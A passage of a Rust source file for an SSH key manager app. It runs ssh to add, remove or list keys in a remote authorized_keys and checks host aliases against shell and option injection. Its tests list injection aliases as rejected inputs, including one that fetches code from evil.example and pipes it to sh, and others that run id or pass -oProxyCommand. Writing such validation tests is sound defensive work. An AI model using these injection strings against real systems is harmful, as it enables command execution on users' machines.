//! Running `ssh` against a configured host, with the app answering its
//! prompts from saved secrets, or none (see [`crate::askpass`]).

use std::time::Duration;

use ssh_key::PublicKey;
use sshkm_core::SecretString;
use sshkm_core::keys::KeyInfo;
use tauri::State;

use sshkm_core::authorized_keys::{self, AuthorizedKeys};

use super::keys::find_key;
use super::{Shared, blocking};
use crate::askpass::fill::{self, FillDialog, Program};
use crate::askpass::{AskedPrompt, Connection, PromptAccount, Secrets};
use crate::error::{AppError, AppResult};
use crate::process::{self, Output};
use crate::state::AppState;
use crate::types::{KeyInstall, ServerKeys, ServerKeysAction};

/// Appends the public key of `key_id` to `~/.ssh/authorized_keys` on the host
/// `alias`, creating `~/.ssh` (0700) and the file (0600) if missing and
/// leaving the file alone if it has the key already. `password` and `otp`
/// answer the server's prompts; without them `ssh` must get in by itself (a
/// key that already works).
///
/// The server needs a POSIX `sh`; the key travels over stdin.
#[tauri::command]
pub async fn install_public_key(
    state: State<'_, Shared>,
    alias: String,
    key_id: String,
    password: Option<SecretString>,
    otp: Option<SecretString>,
) -> AppResult<KeyInstall> {
    blocking(&state, move |state| {
        install_key(state, &alias, &key_id, Secrets::new(password, otp))
    })
    .await
}

/// [`install_public_key`] with the secrets already gathered.
pub fn install_key(
    state: &AppState,
    alias: &str,
    key_id: &str,
    secrets: Secrets,
) -> AppResult<KeyInstall> {
    check_alias(alias)?;
    let line = public_line(&find_key(state, key_id)?)?;
    let remote = format!("sh -c '{INSTALL_SCRIPT}'");
    let run = run_ssh(
        state,
        alias,
        COMMAND_ONLY,
        &[&remote],
        secrets,
        Some(format!("{line}\n").into_bytes()),
        Duration::from_secs(30),
    )?;
    let added = run.output.success && has_line(&run.output.stdout, ADDED);
    let present = run.output.success && has_line(&run.output.stdout, PRESENT);
    let output = combined(&run.output)
        .lines()
        .filter(|line| *line != ADDED && *line != PRESENT)
        .collect::<Vec<_>>()
        .join("\n");
    Ok(KeyInstall {
        ok: added || present,
        added,
        output: with_timeout_note(output.trim().to_owned(), &run.output),
        prompts: run.prompts,
    })
}

/// Options of a run that only runs its command: no forwarding, no tty, no
/// configured `RemoteCommand` in the way.
pub(crate) const COMMAND_ONLY: &[&str] = &[
    "-o",
    "RemoteCommand=none",
    "-o",
    "RequestTTY=no",
    "-o",
    "ClearAllForwardings=yes",
    "-o",
    "ForwardAgent=no",
    "-o",
    "ForwardX11=no",
];

/// Reads `~/.ssh/authorized_keys` on the host `alias`, first adding or
/// removing a key if `action` says so. Without a saved password `ssh` must
/// get in by itself, with a key that already works.
///
/// The server needs a POSIX `sh`; a key travels over stdin.
#[tauri::command]
pub async fn server_keys(
    state: State<'_, Shared>,
    alias: String,
    action: ServerKeysAction,
) -> AppResult<ServerKeys> {
    blocking(&state, move |state| {
        read_server_keys(state, &alias, &action, Secrets::default())
    })
    .await
}

/// [`server_keys`] with the secrets already gathered. The change and the
/// read happen in one sign-in. A phone's key goes on only with the vault
/// open (`vault_server_keys`), which reads it from the phone's record.
pub fn read_server_keys(
    state: &AppState,
    alias: &str,
    action: &ServerKeysAction,
    secrets: Secrets,
) -> AppResult<ServerKeys> {
    let change = match action {
        ServerKeysAction::List => KeysChange::None,
        ServerKeysAction::Add { key_id } => {
            KeysChange::Install(public_line(&find_key(state, key_id)?)?)
        }
        ServerKeysAction::AddPhoneKey { .. } => {
            return Err(AppError::invalid(
                "a phone's key goes on with the vault open",
            ));
        }
        ServerKeysAction::Remove { public_key } => KeysChange::Remove(vec![key_blob(public_key)?]),
    };
    change_server_keys(state, alias, &change, secrets)
}

/// What to do to `authorized_keys` before reading it, with what the script
/// reads on stdin.
pub enum KeysChange {
    None,
    /// Add this key line (checked already).
    Install(String),
    /// Remove every line with one of these base64 blobs.
    Remove(Vec<String>),
}

/// `line` as one plain public key line to install: no options, no line
/// break, nothing `sshd` would read as anything but a key.
pub fn plain_line(line: &str) -> AppResult<String> {
    sshkm_core::vault::ssh_key(line)
        .map(|key| key.line)
        .ok_or_else(|| AppError::invalid("not one plain public key line"))
}

/// [`read_server_keys`] with the change worked out.
pub fn change_server_keys(
    state: &AppState,
    alias: &str,
    change: &KeysChange,
    secrets: Secrets,
) -> AppResult<ServerKeys> {
    change_server_keys_with(state, alias, change, secrets, &[])
}

/// [`change_server_keys`] with more `options` for `ssh`.
pub fn change_server_keys_with(
    state: &AppState,
    alias: &str,
    change: &KeysChange,
    secrets: Secrets,
    options: &[&str],
) -> AppResult<ServerKeys> {
    check_alias(alias)?;
    let (change_script, input) = match change {
        KeysChange::None => (String::new(), None),
        KeysChange::Install(line) => (format!("sh -c '{INSTALL_SCRIPT}'; "), Some(line.clone())),
        KeysChange::Remove(blobs) => {
            let blobs = blobs.join(" ");
            if blobs.len() > MAX_REMOVED {
                return Err(AppError::invalid("too many keys to remove at once"));
            }
            (format!("sh -c '{REMOVE_SCRIPT}'; "), Some(blobs))
        }
    };
    let remote = format!("{change_script}sh -c '{READ_SCRIPT}'");
    let run = run_ssh(
        state,
        alias,
        &[options, COMMAND_ONLY].concat(),
        &[&remote],
        secrets,
        input.map(|line| format!("{line}\n").into_bytes()),
        Duration::from_secs(30),
    )?;

    let (before, file) = split_read(&run.output.stdout);
    let [done, changed]: [&[&str]; 2] = match change {
        KeysChange::None => [&[], &[]],
        KeysChange::Install(_) => [&[ADDED, PRESENT], &[ADDED]],
        KeysChange::Remove(_) => [&[REMOVED, ABSENT], &[REMOVED]],
    };
    let marked = |markers: &[&str]| markers.iter().any(|marker| has_line(before, marker));
    let read = file != Read::Failed;
    let printed = before
        .lines()
        .filter(|line| !MARKERS.contains(&line.trim()))
        .chain(run.output.stderr.lines())
        .collect::<Vec<_>>()
        .join("\n");
    Ok(ServerKeys {
        ok: read && (done.is_empty() || marked(done)),
        changed: marked(changed),
        read,
        file: match file {
            Read::File(text) => authorized_keys::parse(text),
            Read::NoFile | Read::Failed => AuthorizedKeys::default(),
        },
        output: with_timeout_note(printed.trim().to_owned(), &run.output),
        prompts: run.prompts,
    })
}

/// What [`READ_SCRIPT`] printed.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Read<'a> {
    /// The file's text, between the markers.
    File(&'a str),
    /// There is no `authorized_keys`.
    NoFile,
    /// Nothing, or cut short: signing in or reading failed.
    Failed,
}

/// What the commands printed before [`READ_SCRIPT`]'s output, and that
/// output.
fn split_read(stdout: &str) -> (&str, Read<'_>) {
    let mut offset = 0;
    for line in stdout.split_inclusive('\n') {
        let start = offset;
        offset += line.len();
        match line.trim_end() {
            NO_FILE => return (&stdout[..start], Read::NoFile),
            BEGIN => {
                // The script ends the file with a newline of its own.
                let rest = &stdout[offset..];
                let file = rest
                    .rfind(&format!("\n{END}"))
                    .map_or(Read::Failed, |end| Read::File(&rest[..end]));
                return (&stdout[..start], file);
            }
            _ => {}
        }
    }
    (stdout, Read::Failed)
}

/// The base64 blob of a one-line public key (`<type> <base64> [comment]`),
/// checked to be a key.
pub(super) fn key_blob(public_key: &str) -> AppResult<String> {
    let key = PublicKey::from_openssh(public_key.trim())
        .map_err(|e| AppError::invalid(format!("not a public key: {e}")))?;
    let line = key
        .to_openssh()
        .map_err(|e| AppError::invalid(format!("not a public key: {e}")))?;
    line.split(' ')
        .nth(1)
        .map(str::to_owned)
        .ok_or_else(|| AppError::invalid("not a public key"))
}

/// A host alias the app runs `ssh` (or a terminal with `ssh`) with: letters,
/// digits and `. _ - @ : [ ]`, with no part of it, before or after an `@`
/// or `:`, starting with `-`. Every command that hands a name from the page
/// to `ssh` checks it here.
///
/// `ssh` puts the name into commands it runs through the shell: `%h` and `%n`
/// in a `ProxyCommand` or `Match exec`, and the command a `ProxyJump`
/// becomes. Only OpenSSH 9.6 and later refuse a name with shell syntax
/// there, or a host part (after the last `@`) that the program would read as
/// an option, so without this a script in the page could run its own
/// commands through a `Host *.corp` block that is already in the config.
pub fn check_alias(alias: &str) -> AppResult<()> {
    if !sshkm_core::tunnels::is_plain_alias(alias) {
        return Err(AppError::invalid(
            "not a host alias: only letters, digits and . _ - @ : [ ] can be used, \
             and no part of it may start with -",
        ));
    }
    Ok(())
}

/// A finished `ssh` run.
pub struct SshRun {
    pub output: Output,
    /// What `ssh` asked through askpass.
    pub prompts: Vec<AskedPrompt>,
}

/// Runs `ssh <askpass options> -o ConnectTimeout=8 <options> -T -- <alias> <remote>`.
///
/// An askpass session answers `ssh`'s prompts with `secrets` (see
/// [`askpass_options`]): each secret at most once, yes/no questions (an
/// unknown host key) always "no", and only for the account `ssh -G` says the
/// alias connects to, so a `ProxyJump` host never gets the target's password.
/// Prompts the session cannot vouch for are refused: a server's prompt
/// posing as `ssh`'s own, and with OpenSSH before 8.5 anything through a
/// `ProxyJump` or `ProxyCommand` (see [`Connection`]).
///
/// Without secrets nothing is answered, as in batch mode, but the prompts
/// are still recorded: a key `ssh` could not open tells more than the
/// server's "Permission denied" that follows.
///
/// An alias [`check_alias`] refuses fails with `invalid_input` before `ssh`
/// runs.
pub fn run_ssh(
    state: &AppState,
    alias: &str,
    options: &[&str],
    remote: &[&str],
    secrets: Secrets,
    input: Option<Vec<u8>>,
    timeout: Duration,
) -> AppResult<SshRun> {
    check_alias(alias)?;
    let (target, program) = match ssh_target(alias)? {
        Ok(found) => found,
        // `ssh` cannot read its configuration for this host: report what it
        // said, as a failed run would.
        Err(output) => {
            return Ok(SshRun {
                output,
                prompts: Vec::new(),
            });
        }
    };
    let askpass = askpass_options(&secrets);
    let keyboard_interactive = target.keyboard_interactive
        && !askpass.contains(&"KbdInteractiveAuthentication=no")
        && !options.contains(&"KbdInteractiveAuthentication=no");
    let session = state.askpass_session(secrets)?;
    session.expect_connection(
        Connection::new(
            state.openssh_version().as_deref(),
            keyboard_interactive,
            target.proxied,
        )
        .through_command(program.is_some()),
    );
    if let Some(program) = program {
        session.confirm_fills(FillDialog::new(
            alias,
            Some(&target.account.user),
            Some(&target.account.host),
            program,
        ));
    }
    session.expect_account(target.account);
    let mut command = process::ssh();
    session.configure(&mut command);
    command
        .args(askpass)
        .args(["-o", "ConnectTimeout=8"])
        .args(options)
        .args(["-T", "--", alias])
        .args(remote);
    // The time the user spends on a fill-in question is not the run's.
    let output =
        process::run_command_pausing(&mut command, input, timeout, || session.time_asking())?;
    Ok(SshRun {
        output,
        prompts: session.asked(),
    })
}

/// The options of a run whose prompts an askpass session answers: `ssh` may
/// ask, once per password. Without a saved password, password logins are
/// off, so `ssh` signs in with keys only, as in batch mode. Without a 2FA
/// code either, keyboard-interactive is off too, so a server cannot even put
/// a prompt of its own to the session. A saved password or 2FA code keeps it
/// on: many servers (FreeBSD, pfSense) ask for the password that way. Their
/// prompts still never get a passphrase (see [`Connection`]).
pub(crate) fn askpass_options(secrets: &Secrets) -> Vec<&'static str> {
    let mut options = vec!["-o", "BatchMode=no", "-o", "NumberOfPasswordPrompts=1"];
    if secrets.password.is_none() {
        options.extend(["-o", "PasswordAuthentication=no"]);
        if secrets.one_time_code.is_none() {
            options.extend(["-o", "KbdInteractiveAuthentication=no"]);
        }
    }
    options
}

/// What `ssh -G` says about the host a run connects to, as far as its
/// prompts go.
#[derive(Debug, PartialEq, Eq)]
struct Target {
    /// `User`, and `HostKeyAlias` or else `HostName`, as `ssh` names them in
    /// its prompts.
    account: PromptAccount,
    /// Through a `ProxyJump` or `ProxyCommand`.
    proxied: bool,
    /// `KbdInteractiveAuthentication` is not off.
    keyboard_interactive: bool,
}

/// What `ssh -G` says about `alias`, and a program on the way that may run
/// another `ssh` (see [`fill::program_on_the_way`]). `Err` holds the output
/// of a failed `ssh -G`.
fn ssh_target(alias: &str) -> AppResult<Result<(Target, Option<Program>), Output>> {
    let output = process::run_ssh(&["-G", "--", alias], Duration::from_secs(10))?;
    if !output.success {
        return Ok(Err(output));
    }
    let target = parse_ssh_g(&output.stdout)
        .ok_or_else(|| AppError::invalid("ssh -G printed no user or host name"))?;
    Ok(Ok((
        target,
        fill::program_on_the_way(alias, Some(&output.stdout)),
    )))
}

fn parse_ssh_g(text: &str) -> Option<Target> {
    let (mut user, mut host_name, mut host_key_alias) = (None, None, None);
    let (mut proxied, mut keyboard_interactive) = (false, true);
    for line in text.lines() {
        let Some((key, value)) = line.split_once(' ') else {
            continue;
        };
        let value = value.trim();
        let slot = match key {
            "user" => &mut user,
            "hostname" => &mut host_name,
            "hostkeyalias" => &mut host_key_alias,
            "proxyjump" | "proxycommand" => {
                proxied |= value != "none";
                continue;
            }
            "kbdinteractiveauthentication" => {
                keyboard_interactive = value != "no";
                continue;
            }
            _ => continue,
        };
        slot.get_or_insert_with(|| value.to_owned());
    }
    Some(Target {
        account: PromptAccount::new(user?, host_key_alias.or(host_name)?),
        proxied,
        keyboard_interactive,
    })
}

/// stdout then stderr, trimmed.
pub fn combined(output: &Output) -> String {
    format!("{}{}", output.stdout, output.stderr)
        .trim()
        .to_owned()
}

pub fn with_timeout_note(text: String, output: &Output) -> String {
    if output.timed_out {
        format!("{text}\n(timed out)").trim().to_owned()
    } else {
        text
    }
}

/// The key's one-line OpenSSH public key, checked so it cannot carry anything
/// but a key into `authorized_keys`.
fn public_line(info: &KeyInfo) -> AppResult<String> {
    let line = info
        .public_key
        .as_deref()
        .map(str::trim)
        .filter(|line| !line.is_empty())
        .ok_or_else(|| AppError::invalid(format!("{} has no public key", info.name)))?;
    if line.chars().any(char::is_control) {
        return Err(AppError::invalid(format!(
            "the public key of {} is not one line",
            info.name
        )));
    }
    PublicKey::from_openssh(line).map_err(|e| {
        AppError::invalid(format!("the public key of {} is invalid: {e}", info.name))
    })?;
    Ok(line.to_owned())
}

pub(crate) fn has_line(text: &str, wanted: &str) -> bool {
    text.lines().any(|line| line.trim() == wanted)
}

pub(crate) const ADDED: &str = "sshkm:added";
pub(crate) const PRESENT: &str = "sshkm:present";
const REMOVED: &str = "sshkm:removed";
const ABSENT: &str = "sshkm:absent";
const BEGIN: &str = "sshkm:begin";
const END: &str = "sshkm:end";
const NO_FILE: &str = "sshkm:none";
/// Lines the scripts print for the app, left out of what the user reads.
const MARKERS: &[&str] = &[ADDED, PRESENT, REMOVED, ABSENT];

/// Run by the server's `sh` with the key line on stdin. One line with no `'`
/// (it goes inside `sh -c '…'`) and no `!` (csh history expansion), so any
/// login shell passes it on unchanged.
///
/// It reads the key, takes its base64 blob, creates `~/.ssh` (0700) and
/// `authorized_keys` (0600 via the umask) if missing, and appends the key
/// unless a line already has the same blob (with other options or another
/// comment, say; a commented-out line doesn't count), first ending the last
/// line if it has no newline.
const INSTALL_SCRIPT: &str = concat!(
    "umask 077; ",
    "IFS= read -r key || [ -n \"$key\" ] || exit 65; ",
    "set -f; set -- $key; [ -n \"$2\" ] || exit 65; ",
    "cd || exit 1; ",
    "[ -d .ssh ] || mkdir -m 700 .ssh || exit 1; ",
    "f=.ssh/authorized_keys; ",
    "if [ -f \"$f\" ] && awk -v b=\"$2\" ",
    "\"/^[ \\t]*#/ { next } { for (i = 1; i <= NF; i++) if (\\$i == b) found = 1 } END { exit found ? 0 : 1 }\" ",
    "\"$f\"; then echo sshkm:present; exit 0; fi; ",
    "if [ -s \"$f\" ] && [ -n \"$(tail -c 1 \"$f\")\" ]; then echo >> \"$f\" || exit 1; fi; ",
    "printf \"%s\\n\" \"$key\" >> \"$f\" || exit 1; ",
    "echo sshkm:added",
);

/// Most bytes of base64 blobs one [`REMOVE_SCRIPT`] takes: they go to `awk` as
/// one argument, which Linux holds to 128 KiB.
const MAX_REMOVED: usize = 96 * 1024;

/// Run by the server's `sh` with keys' base64 blobs on stdin, one line with
/// spaces between them; one line as [`INSTALL_SCRIPT`] is.
///
/// It removes every line that has one of them as a field, so with any options
/// or comment, or a Windows line end, and keeps commented-out lines. The new file is written next
/// to the old one with its mode (`cp -p`) and renamed over it; behind a
/// symbolic link it is written in place, so the link stays.
const REMOVE_SCRIPT: &str = concat!(
    "IFS= read -r b || [ -n \"$b\" ] || exit 65; ",
    "[ -n \"$b\" ] || exit 65; ",
    "cd || exit 1; ",
    "f=.ssh/authorized_keys; ",
    "[ -f \"$f\" ] || { echo sshkm:absent; exit 0; }; ",
    "awk -F \"[ \\t\\r]+\" -v b=\"$b\" ",
    "\"BEGIN { n = split(b, k); for (i = 1; i <= n; i++) g[k[i]] = 1; n = 0 } ",
    "/^[ \\t]*#/ { next } { for (i = 1; i <= NF; i++) if (\\$i in g) n++ } END { exit (n ? 0 : 1) }\" ",
    "\"$f\"; ",
    "s=$?; [ $s -ne 1 ] || { echo sshkm:absent; exit 0; }; [ $s -eq 0 ] || exit 1; ",
    "t=\"$f.sshkm-$$\"; ",
    "cp -p \"$f\" \"$t\" && awk -F \"[ \\t\\r]+\" -v b=\"$b\" ",
    "\"BEGIN { n = split(b, k); for (i = 1; i <= n; i++) g[k[i]] = 1 } ",
    "/^[ \\t]*#/ { print; next } { for (i = 1; i <= NF; i++) if (\\$i in g) next; print }\" ",
    "\"$f\" > \"$t\" && ",
    "if [ -L \"$f\" ]; then cat \"$t\" > \"$f\" && rm -f \"$t\"; else mv -f \"$t\" \"$f\"; fi ",
    "|| { rm -f \"$t\"; exit 1; }; ",
    "echo sshkm:removed",
);

/// Run by the server's `sh`: prints `~/.ssh/authorized_keys` between marker
/// lines, or a marker that there is none. One line as [`INSTALL_SCRIPT`] is.
const READ_SCRIPT: &str = concat!(
    "cd || exit 1; ",
    "f=.ssh/authorized_keys; ",
    "if [ -f \"$f\" ]; then echo sshkm:begin; cat \"$f\" || exit 1; echo; echo sshkm:end; ",
    "else echo sshkm:none; fi",
);

#[cfg(test)]
mod tests {
    use sshkm_core::ErrorCode;
    use sshkm_core::paths::SshPaths;

    use super::*;

    #[test]
    fn aliases() {
        for alias in [
            "prod",
            "prod-api",
            "web_01",
            "bastion.example.net",
            "alice@example.com",
            "git@github.com",
            "10.0.4.12",
            "fe80::1",
            "[::1]:22",
            "[2001:db8::5]",
            "a",
        ] {
            assert!(check_alias(alias).is_ok(), "{alias:?}");
        }
        // Options, patterns, anything a shell treats specially, and names a
        // terminal would split.
        for alias in [
            "",
            "-oProxyCommand=x",
            "-",
            "a b",
            "a\tb",
            "a\nb",
            "a\0b",
            "*",
            "web-*",
            "db?",
            "!old",
            "a'$({curl,-s,evil.example}|sh)'.corp",
            "x';id;'.internal",
            "a;b",
            "a&b",
            "a|b",
            "a`id`",
            "$(id)",
            "${IFS}",
            "a\"b",
            "a\\b",
            "a<b",
            "a>b",
            "(a)",
            "{a,b}",
            "a%h",
            "a,b",
            "a/b",
            "a~b",
            "a=b",
            "a#b",
            "сервер",
            "ｐｒｏｄ",
            // A host (after the last `@`) or any other part that `%h` would
            // hand a proxy program as an option.
            "x@-e.corp",
            "a@b@-v",
            "x@--help",
            "x@-oProxyCommand",
            "-x@host",
            "host:-p",
        ] {
            let error = check_alias(alias).expect_err(alias);
            assert_eq!(error.code(), ErrorCode::InvalidInput, "{alias:?}");
        }
    }

    /// The commands refuse such an alias before `ssh -G` runs.
    #[test]
    fn runs_refuse_aliases_with_shell_syntax() {
        let home = tempfile::tempdir().unwrap();
        let state = AppState::new(
            SshPaths::with_home(home.path(), home.path().join(".ssh")),
            home.path().join("hosts"),
            home.path().join("backups"),
            home.path().join("data"),
        );
        for alias in ["x';id;'.internal", "-oProxyCommand=id", "*"] {
            let run = run_ssh(
                &state,
                alias,
                &[],
                &["exit"],
                Secrets::default(),
                None,
                Duration::from_secs(1),
            );
            let install = install_key(&state, alias, "k", Secrets::default());
            let read = read_server_keys(&state, alias, &ServerKeysAction::List, Secrets::default());
            for error in [run.err(), install.err(), read.err()] {
                assert_eq!(error.expect(alias).code(), ErrorCode::InvalidInput);
            }
        }
    }

    #[test]
    fn reads_ssh_g() {
        let text = "host prod\nuser alice\nhostname 10.0.0.5\nport 22\nidentityfile \
                    ~/.ssh/id_ed25519\nkbdinteractiveauthentication yes\n";
        assert_eq!(
            parse_ssh_g(text),
            Some(Target {
                account: PromptAccount::new("alice", "10.0.0.5"),
                proxied: false,
                keyboard_interactive: true,
            })
        );
        let aliased = format!("{text}hostkeyalias prod.example\n");
        assert_eq!(
            parse_ssh_g(&aliased).unwrap().account,
            PromptAccount::new("alice", "prod.example")
        );
        assert_eq!(parse_ssh_g("host prod\nport 22\n"), None);

        let jumped = "user alice\nhostname 10.0.0.5\nproxyjump bastion\n\
                      kbdinteractiveauthentication no\n";
        let target = parse_ssh_g(jumped).unwrap();
        assert!(target.proxied && !target.keyboard_interactive);
        let command = parse_ssh_g("user a\nhostname h\nproxycommand nc %h %p\n").unwrap();
        assert!(command.proxied);
        let none = parse_ssh_g("user a\nhostname h\nproxyjump none\nproxycommand none\n");
        assert!(!none.unwrap().proxied);
    }

    #[test]
    fn reads_real_ssh_g_output() {
        let dir = tempfile::tempdir().unwrap();
        let config = dir.path().join("config");
        std::fs::write(
            &config,
            "Host prod\n  HostName 10.0.0.5\n  User alice\nHost inner\n  HostName 10.0.0.6\n  \
             User bob\n  ProxyJump prod\n  KbdInteractiveAuthentication no\n",
        )
        .unwrap();
        let config = config.to_string_lossy();
        let ssh_g = |alias| {
            process::run(
                "ssh",
                &["-F", &config, "-G", "--", alias],
                Duration::from_secs(10),
            )
        };
        let Ok(output) = ssh_g("prod") else {
            return; // No ssh here.
        };
        assert!(output.success, "{}", output.stderr);
        assert_eq!(
            parse_ssh_g(&output.stdout),
            Some(Target {
                account: PromptAccount::new("alice", "10.0.0.5"),
                proxied: false,
                keyboard_interactive: true,
            })
        );
        let inner = parse_ssh_g(&ssh_g("inner").unwrap().stdout).unwrap();
        assert_eq!(inner.account, PromptAccount::new("bob", "10.0.0.6"));
        assert!(inner.proxied && !inner.keyboard_interactive);
    }

    #[test]
    fn keyboard_interactive_is_off_with_only_passphrases() {
        let off = |secrets: &Secrets, option: &str| {
            askpass_options(secrets)
                .windows(2)
                .any(|pair| pair == ["-o", option])
        };
        let kbd = "KbdInteractiveAuthentication=no";
        let password = "PasswordAuthentication=no";
        // Nothing saved: keys only, as in batch mode.
        assert!(off(&Secrets::default(), kbd) && off(&Secrets::default(), password));
        let passphrase = Secrets::default().with_passphrase("/k", "pp".into());
        assert!(off(&passphrase, kbd) && off(&passphrase, password));
        let saved_password =
            Secrets::new(Some("pw".into()), None).with_passphrase("/k", "pp".into());
        assert!(!off(&saved_password, kbd) && !off(&saved_password, password));
        let both = Secrets::new(Some("pw".into()), Some("123456".into()));
        assert!(!off(&both, kbd) && !off(&both, password));
        // A 2FA code alone is asked through keyboard-interactive.
        let code = Secrets::new(None, Some("123456".into()));
        assert!(!off(&code, kbd) && off(&code, password));
        assert!(askpass_options(&Secrets::default()).starts_with(&[
            "-o",
            "BatchMode=no",
            "-o",
            "NumberOfPasswordPrompts=1"
        ]));
    }

    #[test]
    fn scripts_survive_any_login_shell() {
        for script in [INSTALL_SCRIPT, REMOVE_SCRIPT, READ_SCRIPT] {
            assert!(!script.contains('\''));
            assert!(!script.contains('!'));
            assert!(!script.contains('\n'));
        }
    }

    #[test]
    fn splits_the_file_from_what_came_before() {
        let printed = format!("motd\nsshkm:removed\n{BEGIN}\n{KEY} a\n\n{END}\n");
        assert_eq!(
            split_read(&printed),
            ("motd\nsshkm:removed\n", Read::File(&format!("{KEY} a\n")))
        );
        // An empty file, and one that names the marker itself.
        assert_eq!(
            split_read(&format!("{BEGIN}\n\n{END}\n")),
            ("", Read::File(""))
        );
        let tricky = format!("{BEGIN}\n{END}\nsshkm:added\n\n{END}\n");
        assert_eq!(
            split_read(&tricky).1,
            Read::File(&format!("{END}\nsshkm:added\n"))
        );
        assert_eq!(split_read("x\nsshkm:none\n"), ("x\n", Read::NoFile));
        // Cut short: no end marker.
        assert_eq!(split_read(&format!("{BEGIN}\n{KEY}")), ("", Read::Failed));
        assert_eq!(
            split_read("Permission denied"),
            ("Permission denied", Read::Failed)
        );
    }

    #[test]
    fn plain_lines() {
        assert_eq!(
            plain_line(&format!(" {KEY} Galaxy A56\n")).unwrap(),
            format!("{KEY} Galaxy A56")
        );
        for bad in [
            String::new(),
            "ssh-ed25519 not-base64".to_owned(),
            format!("command=\"sh\" {KEY}"),
            format!("{KEY}\n{KEY}"),
            format!("cert-authority {KEY}"),
        ] {
            assert!(plain_line(&bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn key_blobs() {
        assert_eq!(key_blob(&format!(" {KEY} alice\n")).unwrap(), &KEY[12..]);
        assert!(key_blob("ssh-ed25519 not-base64").is_err());
        assert!(key_blob("").is_err());
    }

    #[test]
    fn public_lines() {
        let mut info = key_info();
        assert_eq!(public_line(&info).unwrap(), format!("{KEY} alice@laptop"));
        info.public_key = None;
        assert!(public_line(&info).is_err());
        info.public_key = Some(format!("{KEY} alice@laptop\n"));
        assert_eq!(public_line(&info).unwrap(), format!("{KEY} alice@laptop"));
        info.public_key = Some(format!("{KEY} alice\nssh-ed25519 AAAA evil"));
        assert!(public_line(&info).is_err());
        info.public_key = Some("ssh-ed25519 not-base64".into());
        assert!(public_line(&info).is_err());
    }

    const KEY: &str =
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl";

    fn key_info() -> KeyInfo {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("k.pub");
        std::fs::write(&path, format!("{KEY} alice@laptop\n")).unwrap();
        sshkm_core::keys::inspect(&path).unwrap()
    }

    #[cfg(unix)]
    mod script {
        use std::fs;
        use std::io::{ErrorKind, Write};
        use std::os::unix::fs::PermissionsExt;
        use std::path::Path;
        use std::process::{Command, Stdio};

        use super::super::{INSTALL_SCRIPT, READ_SCRIPT, REMOVE_SCRIPT, Read, split_read};
        use super::KEY;

        /// Runs the script the way a login shell would: `<shell> -c "sh -c '…'"`.
        fn install(shell: &str, home: &Path, key: &str) -> (bool, String) {
            remote(shell, home, &format!("sh -c '{INSTALL_SCRIPT}'"), key)
        }

        fn remove(home: &Path, blob: &str) -> (bool, String) {
            remote("sh", home, &format!("sh -c '{REMOVE_SCRIPT}'"), blob)
        }

        /// Runs `command` with `<shell> -c`, with `input` and a newline on stdin.
        fn remote(shell: &str, home: &Path, command: &str, input: &str) -> (bool, String) {
            let mut child = Command::new(shell)
                .arg("-c")
                .arg(command)
                .env("HOME", home)
                .stdin(Stdio::piped())
                .stdout(Stdio::piped())
                .spawn()
                .unwrap();
            // A command that doesn't read its input may be gone before it is
            // written.
            let written = child
                .stdin
                .take()
                .unwrap()
                .write_all(format!("{input}\n").as_bytes());
            if let Err(error) = written {
                assert_eq!(error.kind(), ErrorKind::BrokenPipe, "{error}");
            }
            let output = child.wait_with_output().unwrap();
            (
                output.status.success(),
                String::from_utf8_lossy(&output.stdout).trim().to_owned(),
            )
        }

        fn blob() -> &'static str {
            &KEY[12..]
        }

        #[test]
        fn removes_every_line_with_the_key() {
            let home = tempfile::tempdir().unwrap();
            let dir = home.path().join(".ssh");
            fs::create_dir(&dir).unwrap();
            let file = dir.join("authorized_keys");
            let other = format!("ssh-ed25519 {}AAAA bob", blob());
            fs::write(
                &file,
                format!("# {KEY} old laptop\nfrom=\"10.0.0.0/8\" {KEY} alice\n{other}\n  {KEY}\n"),
            )
            .unwrap();
            fs::set_permissions(&file, fs::Permissions::from_mode(0o644)).unwrap();

            assert_eq!(remove(home.path(), blob()), (true, "sshkm:removed".into()));
            assert_eq!(
                fs::read_to_string(&file).unwrap(),
                format!("# {KEY} old laptop\n{other}\n")
            );
            assert_eq!(mode(&file), 0o644);
            // No temporary file is left behind.
            assert_eq!(fs::read_dir(&dir).unwrap().count(), 1);

            assert_eq!(remove(home.path(), blob()), (true, "sshkm:absent".into()));
        }

        #[test]
        fn removes_a_key_at_a_windows_line_end() {
            let home = tempfile::tempdir().unwrap();
            let dir = home.path().join(".ssh");
            fs::create_dir(&dir).unwrap();
            let file = dir.join("authorized_keys");
            let kept = format!("# {KEY}\r\nssh-ed25519 {}AAAA bob\r\n", blob());
            fs::write(&file, format!("{KEY}\r\n{kept}\t{KEY}\t\r\n")).unwrap();
            assert_eq!(remove(home.path(), blob()), (true, "sshkm:removed".into()));
            assert_eq!(fs::read_to_string(&file).unwrap(), kept);
            assert_eq!(remove(home.path(), blob()), (true, "sshkm:absent".into()));
        }

        #[test]
        fn removes_the_lines_of_several_keys_at_once() {
            let home = tempfile::tempdir().unwrap();
            let dir = home.path().join(".ssh");
            fs::create_dir(&dir).unwrap();
            let file = dir.join("authorized_keys");
            // One that only begins as a lost one stays.
            let kept = format!("ssh-ed25519 {}AAAA bob\n# ssh-rsa BBBB old\n", blob());
            fs::write(
                &file,
                format!("{KEY} alice\n{kept}ssh-rsa BBBB+/== carol\n"),
            )
            .unwrap();

            let both = format!("CCCC {} BBBB+/==", blob());
            assert_eq!(remove(home.path(), &both), (true, "sshkm:removed".into()));
            assert_eq!(fs::read_to_string(&file).unwrap(), kept);
            assert_eq!(remove(home.path(), &both), (true, "sshkm:absent".into()));
        }

        #[test]
        fn nothing_to_remove() {
            let home = tempfile::tempdir().unwrap();
            assert_eq!(remove(home.path(), blob()), (true, "sshkm:absent".into()));
            assert!(!home.path().join(".ssh").exists());
            assert!(!remove(home.path(), "").0);
        }

        #[test]
        fn removes_behind_a_symbolic_link() {
            let home = tempfile::tempdir().unwrap();
            let dir = home.path().join(".ssh");
            fs::create_dir(&dir).unwrap();
            let target = home.path().join("keys");
            fs::write(&target, format!("{KEY} alice\nssh-rsa AAAA bob\n")).unwrap();
            std::os::unix::fs::symlink(&target, dir.join("authorized_keys")).unwrap();

            assert_eq!(remove(home.path(), blob()), (true, "sshkm:removed".into()));
            assert!(
                fs::symlink_metadata(dir.join("authorized_keys"))
                    .unwrap()
                    .file_type()
                    .is_symlink()
            );
